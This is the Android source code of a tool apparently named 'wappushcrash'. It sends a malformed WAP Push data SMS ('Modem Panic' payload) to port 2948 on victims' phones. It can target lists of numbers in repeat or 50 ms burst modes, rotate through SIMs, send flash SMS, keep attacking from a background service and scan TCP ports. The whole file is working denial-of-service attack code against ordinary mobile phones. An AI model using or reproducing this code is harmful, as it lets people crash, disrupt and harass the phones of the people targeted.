package com.markb.wappushcrash;

import android.Manifest;
import android.app.Activity;
import android.app.AlertDialog;
import android.app.PendingIntent;
import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.content.IntentFilter;
import android.content.pm.PackageManager;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.os.VibrationEffect;
import android.os.Vibrator;
import android.telephony.SmsManager;
import android.telephony.SubscriptionInfo;
import android.telephony.SubscriptionManager;
import android.text.method.ScrollingMovementMethod;
import android.view.LayoutInflater;
import android.view.MotionEvent;
import android.view.View;
import android.widget.ArrayAdapter;
import android.widget.Button;
import android.widget.EditText;
import android.widget.Spinner;
import android.widget.Switch;
import android.widget.TextView;
import android.widget.Toast;

import java.io.IOException;
import java.net.InetSocketAddress;
import java.net.Socket;
import java.text.SimpleDateFormat;
import java.util.ArrayList;
import java.util.Date;
import java.util.List;
import java.util.Locale;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;

public class MainActivity extends Activity {

    private static final byte[][] PRESET_PDUS = {
        {0x01, 0x06, (byte) 0x88, (byte) 0x80, (byte) 0x80, (byte) 0x80, 0x00, (byte) 0xBE}
    };

    private static final String ACTION_SMS_SENT = "com.markb.wappushcrash.SMS_SENT";
    private static final String ACTION_SMS_DELIVERED = "com.markb.wappushcrash.SMS_DELIVERED";

    private EditText phoneInput, delayInput, maxPacketsInput, customHexInput;
    private Spinner senderSpinner, profileSpinner;
    private Switch silentModeSwitch;
    private TextView status;
    private Button repeatBtn, stopBtn;
    private TextView aboutBtn;
    private Button scanPortsBtn, backgroundBtn, flashSmsBtn;

    private List<SubscriptionInfo> subs;
    private List<String> targetList = new ArrayList<>();
    private int currentTargetIndex = 0;

    private boolean isRepeating = false;
    private boolean isBurstMode = false;
    private final Handler repeatHandler = new Handler(Looper.getMainLooper());
    private Runnable repeatRunnable;
    private int repeatCount = 0;
    private int maxPackets = 0;
    private long intervalDelay = 1200;
    private int currentSubIndex = 0;
    private boolean useFlashSms = false;

    private BroadcastReceiver smsSentReceiver;
    private BroadcastReceiver smsDeliveredReceiver;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.activity_main);

        phoneInput = findViewById(R.id.phoneInput);
        senderSpinner = findViewById(R.id.senderSpinner);
        profileSpinner = findViewById(R.id.profileSpinner);
        customHexInput = findViewById(R.id.customHexInput);
        status = findViewById(R.id.status);
        aboutBtn = findViewById(R.id.aboutBtn);
        delayInput = findViewById(R.id.delayInput);
        maxPacketsInput = findViewById(R.id.maxPacketsInput);
        silentModeSwitch = findViewById(R.id.silentModeSwitch);
        scanPortsBtn = findViewById(R.id.scanPortsBtn);
        backgroundBtn = findViewById(R.id.backgroundBtn);
        flashSmsBtn = findViewById(R.id.flashSmsBtn);

        status.setMovementMethod(new ScrollingMovementMethod());
        status.setOnTouchListener((v, event) -> {
            v.getParent().requestDisallowInterceptTouchEvent(true);
            if ((event.getAction() & MotionEvent.ACTION_MASK) == MotionEvent.ACTION_UP) {
                v.getParent().requestDisallowInterceptTouchEvent(false);
            }
            v.performClick();
            return false;
        });

        aboutBtn.setOnClickListener(v -> {
            AlertDialog.Builder builder = new AlertDialog.Builder(MainActivity.this);
            View dialogView = LayoutInflater.from(MainActivity.this).inflate(R.layout.dialog_about, null);
            builder.setView(dialogView);
            AlertDialog dialog = builder.create();
            if (dialog.getWindow() != null) {
                dialog.getWindow().setBackgroundDrawableResource(android.R.color.transparent);
            }
            dialogView.findViewById(R.id.closeBtn).setOnClickListener(view -> dialog.dismiss());
            dialog.show();
        });

        new Handler(Looper.getMainLooper()).postDelayed(() -> {
            if (!isFinishing()) aboutBtn.performClick();
        }, 300);

        Button sendBtn = findViewById(R.id.sendBtn);
        repeatBtn = findViewById(R.id.repeatBtn);
        stopBtn = findViewById(R.id.stopBtn);

        sendBtn.setOnClickListener(v -> sendCrashSms());
        repeatBtn.setOnClickListener(v -> toggleRepeat(false));
        repeatBtn.setOnLongClickListener(v -> {
            toggleRepeat(true);
            return true;
        });
        stopBtn.setOnClickListener(v -> stopRepeating());

        flashSmsBtn.setOnClickListener(v -> {
            useFlashSms = !useFlashSms;
            flashSmsBtn.setText(useFlashSms ? "FLASH: ON" : "FLASH: OFF");
        });

        scanPortsBtn.setOnClickListener(v -> scanPorts());

        backgroundBtn.setOnClickListener(v -> startBackgroundAttack());

        String[] profiles = {
            "WAP Push Port 2948 (Modem Panic)",
            "Custom Hex PDU"
        };
        ArrayAdapter<String> profileAdapter = new ArrayAdapter<>(this, android.R.layout.simple_spinner_item, profiles);
        profileAdapter.setDropDownViewResource(android.R.layout.simple_spinner_dropdown_item);
        profileSpinner.setAdapter(profileAdapter);

        smsSentReceiver = new BroadcastReceiver() {
            @Override
            public void onReceive(Context context, Intent intent) {
                if (getResultCode() != Activity.RESULT_OK) {
                    appendLog("[X] RADIO STACK: Send Failed (" + getResultCode() + ")");
                }
            }
        };

        smsDeliveredReceiver = new BroadcastReceiver() {
            @Override
            public void onReceive(Context context, Intent intent) {
                if (getResultCode() == Activity.RESULT_OK) {
                    appendLog("[!] CARRIER ACK: DELIVERED");
                }
            }
        };

        int receiverFlags = android.os.Build.VERSION.SDK_INT >= 33 ? Context.RECEIVER_EXPORTED : 0;
        registerReceiver(smsSentReceiver, new IntentFilter(ACTION_SMS_SENT), receiverFlags);
        registerReceiver(smsDeliveredReceiver, new IntentFilter(ACTION_SMS_DELIVERED), receiverFlags);

        requestPermissions(new String[] {
            Manifest.permission.SEND_SMS,
            Manifest.permission.READ_PHONE_NUMBERS,
            Manifest.permission.READ_PHONE_STATE,
            Manifest.permission.VIBRATE,
            Manifest.permission.POST_NOTIFICATIONS
        }, 1);

        populateSubs();
    }

    private void startBackgroundAttack() {
        parseTargets();
        if (targetList.isEmpty()) { status.setText("Enter target phone number(s)."); return; }

        Intent serviceIntent = new Intent(this, AttackService.class);
        serviceIntent.setAction("START_ATTACK");
        serviceIntent.putExtra("targets", targetList.toArray(new String[0]));
        serviceIntent.putExtra("delay", intervalDelay);
        serviceIntent.putExtra("maxPackets", maxPackets);
        serviceIntent.putExtra("subId", getCurrentSubId());
        serviceIntent.putExtra("pdu", getActivePdu());
        serviceIntent.putExtra("flashSms", useFlashSms);
        
        startForegroundService(serviceIntent);
        status.setText("Background attack started...");
    }

    private void scanPorts() {
        String target = phoneInput.getText().toString().trim();
        if (target.isEmpty()) { status.setText("Enter target IP/host for scan."); return; }
        status.setText("Scanning ports 1-1024...");
        ExecutorService executor = Executors.newSingleThreadExecutor();
        executor.execute(() -> {
            StringBuilder found = new StringBuilder("Open Ports:\n");
            for (int port = 1; port <= 1024; port++) {
                try (Socket socket = new Socket()) {
                    socket.connect(new InetSocketAddress(target, port), 50);
                    found.append("Port ").append(port).append(" OPEN\n");
                } catch (IOException ignored) {}
            }
            runOnUiThread(() -> status.setText(found.toString()));
        });
    }

    private void parseTargets() {
        String input = phoneInput.getText().toString().trim();
        targetList.clear();
        if (input.isEmpty()) return;
        String[] parts = input.split(",");
        for (String p : parts) {
            String clean = p.trim();
            if (!clean.isEmpty()) targetList.add(clean);
        }
        currentTargetIndex = 0;
    }

    private String getNextTarget() {
        if (targetList.isEmpty()) return "";
        String target = targetList.get(currentTargetIndex);
        currentTargetIndex = (currentTargetIndex + 1) % targetList.size();
        return target;
    }

    private byte[] getActivePdu() {
        String customHex = customHexInput.getText().toString().trim();
        if (!customHex.isEmpty()) return parseHexBytes(customHex);
        return PRESET_PDUS[0];
    }

    private byte[] parseHexBytes(String hexStr) {
        if (hexStr == null || hexStr.trim().isEmpty()) return PRESET_PDUS[0];
        String clean = hexStr.replaceAll("[^0-9A-Fa-f]", "");
        if (clean.length() % 2 != 0) clean = "0" + clean;
        byte[] data = new byte[clean.length() / 2];
        for (int i = 0; i < data.length; i++) {
            try { data[i] = (byte) Integer.parseInt(clean.substring(i * 2, i * 2 + 2), 16); } catch (Exception ignored) {}
        }
        return data.length > 0 ? data : PRESET_PDUS[0];
    }

    private void appendLog(String message) {
        if (silentModeSwitch.isChecked() && isRepeating) return;
        status.append("\n" + message);
        if (isRepeating) scrollToBottom();
    }

    private void scrollToBottom() {
        if (status != null) {
            status.post(() -> {
                if (status.getLayout() != null) {
                    int scrollAmount = status.getLayout().getLineTop(status.getLineCount()) - status.getHeight();
                    status.scrollTo(0, Math.max(0, scrollAmount));
                }
            });
        }
    }

    @Override
    protected void onDestroy() {
        super.onDestroy();
        stopRepeating();
        if (smsSentReceiver != null) unregisterReceiver(smsSentReceiver);
        if (smsDeliveredReceiver != null) unregisterReceiver(smsDeliveredReceiver);
    }

    @Override
    protected void onPause() { super.onPause(); }

    @Override
    public void onRequestPermissionsResult(int requestCode, String[] permissions, int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        populateSubs();
    }

    private void populateSubs() {
        try {
            SubscriptionManager sm = (SubscriptionManager) getSystemService(Context.TELEPHONY_SUBSCRIPTION_SERVICE);
            if (sm == null) return;
            if (checkSelfPermission(Manifest.permission.READ_PHONE_STATE) != PackageManager.PERMISSION_GRANTED) return;
            subs = sm.getActiveSubscriptionInfoList();
            if (subs == null || subs.isEmpty()) return;

            String[] items = new String[subs.size()];
            for (int i = 0; i < subs.size(); i++) {
                SubscriptionInfo s = subs.get(i);
                items[i] = "subId " + s.getSubscriptionId() + " — " + s.getDisplayName();
            }
            ArrayAdapter<String> adapter = new ArrayAdapter<>(this, android.R.layout.simple_spinner_item, items);
            adapter.setDropDownViewResource(android.R.layout.simple_spinner_dropdown_item);
            senderSpinner.setAdapter(adapter);
            status.setText("System ready.");
        } catch (Exception e) { status.setText("SIM error: " + e.getMessage()); }
    }

    private void toggleRepeat(boolean burst) {
        if (isRepeating) stopRepeating();
        else startRepeating(burst);
    }

    private void startRepeating(boolean burst) {
        parseTargets();
        if (targetList.isEmpty()) { status.setText("Enter target phone number(s)."); return; }
        if (checkSelfPermission(Manifest.permission.SEND_SMS) != PackageManager.PERMISSION_GRANTED) return;
        
        try {
            intervalDelay = Long.parseLong(delayInput.getText().toString().trim());
            maxPackets = Integer.parseInt(maxPacketsInput.getText().toString().trim());
        } catch (NumberFormatException e) {
            intervalDelay = burst ? 50 : 1200;
            maxPackets = 0;
        }

        isRepeating = true;
        isBurstMode = burst;
        repeatCount = 0;
        currentSubIndex = 0;
        
        repeatBtn.setText(isBurstMode ? "BURST" : "STOP");
        status.setText("[STREAM ACTIVE] Delay: " + intervalDelay + "ms | Max: " + (maxPackets == 0 ? "Inf" : maxPackets));

        repeatRunnable = new Runnable() {
            @Override
            public void run() {
                if (!isRepeating) return;
                if (maxPackets > 0 && repeatCount >= maxPackets) {
                    appendLog("[!] Max packets reached. Auto-stopping.");
                    stopRepeating();
                    return;
                }
                boolean success = executeSend(false, getNextTarget());
                if (success) {
                    repeatCount++;
                    appendLog("Packet #" + repeatCount + " -> " + getNextTarget());
                }
                repeatHandler.postDelayed(this, intervalDelay);
            }
        };
        repeatHandler.post(repeatRunnable);
    }

    private int getCurrentSubId() {
        if (subs == null || subs.isEmpty()) return -1;
        if (isBurstMode) {
            currentSubIndex = (currentSubIndex + 1) % subs.size();
        } else {
            currentSubIndex = senderSpinner.getSelectedItemPosition();
            if (currentSubIndex < 0 || currentSubIndex >= subs.size()) currentSubIndex = 0;
        }
        return subs.get(currentSubIndex).getSubscriptionId();
    }

    private void stopRepeating() {
        if (!isRepeating) return;
        isRepeating = false;
        if (repeatRunnable != null) repeatHandler.removeCallbacks(repeatRunnable);
        repeatBtn.setText("REPEAT");
        appendLog("[STREAM HALTED] Total: " + repeatCount);
    }

    private void sendCrashSms() {
        parseTargets();
        if (targetList.isEmpty()) { status.setText("Enter target phone number(s)."); return; }
        executeSend(true, targetList.get(0));
    }

    private boolean executeSend(boolean updateStatus, String dest) {
        if (dest.isEmpty()) return false;
        try {
            int subId = getCurrentSubId();
            byte[] pdu = getActivePdu();

            PendingIntent sentPI = PendingIntent.getBroadcast(this, 0, new Intent(ACTION_SMS_SENT), PendingIntent.FLAG_IMMUTABLE);
            PendingIntent deliveredPI = PendingIntent.getBroadcast(this, 0, new Intent(ACTION_SMS_DELIVERED), PendingIntent.FLAG_IMMUTABLE);

            SmsManager mgr = getSystemService(SmsManager.class).createForSubscriptionId(subId);
            
            if (useFlashSms) {
                mgr.sendTextMessage(dest, null, new String(pdu), sentPI, deliveredPI);
            } else {
                mgr.sendDataMessage(dest, null, (short) 2948, pdu, sentPI, deliveredPI);
            }

            if (!silentModeSwitch.isChecked() && updateStatus) {
                Vibrator vibrator = getSystemService(Vibrator.class);
                if (vibrator != null) vibrator.vibrate(VibrationEffect.createOneShot(250, VibrationEffect.DEFAULT_AMPLITUDE));
                status.setText("Dispatched to " + dest + " via SubId " + subId);
            }
            return true;
        } catch (Exception e) {
            if (updateStatus) status.setText("Send error: " + e.getMessage());
            return false;
        }
    }
}
